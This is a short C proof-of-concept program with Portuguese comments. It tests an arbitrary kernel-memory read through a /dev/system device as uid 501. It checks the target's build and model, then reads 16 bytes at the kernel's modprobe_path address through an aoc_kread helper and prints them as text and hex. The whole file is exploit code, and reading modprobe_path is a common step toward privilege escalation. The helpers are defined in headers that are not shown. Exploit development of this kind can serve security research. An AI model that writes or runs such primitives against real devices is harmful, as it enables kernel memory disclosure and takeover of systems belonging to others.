/* sysr.c - teste de leitura arbitraria via /dev/system (uid 501).
 * Gate por build/kernel/modelo antes de usar o offset (aoc_target.h). */
#include <stdio.h>
#include "aoc_poc.h"
#include "aoc_target.h"

int main(void) {
    aoc_target_t t;
    char why[256];
    if (!aoc_detect_target(&t, why, sizeof(why))) {
        fprintf(stderr, "TARGET FAIL: %s\n", why);
        return 2;
    }
    printf("TARGET ok id=%s build=%s model=%s/%s\n", t.id, t.build, t.model_number, t.model_name);
    int fd = aoc_open_system();
    if (fd < 0) { perror("open /dev/system"); return 1; }
    unsigned char buf[64];
    memset(buf, 0x41, sizeof(buf));
    int rc = aoc_kread(fd, t.modprobe_path, buf, 16);
    printf("read rc=%d errno=%d data='", rc, errno);
    for (int i = 0; i < 16; i++) {
        unsigned char c = buf[i];
        putchar((c >= 32 && c < 127) ? c : '.');
    }
    printf("' hex=");
    for (int i = 0; i < 16; i++) printf("%02x ", buf[i]);
    printf("\n");
    close(fd);
    return rc ? 1 : 0;
}
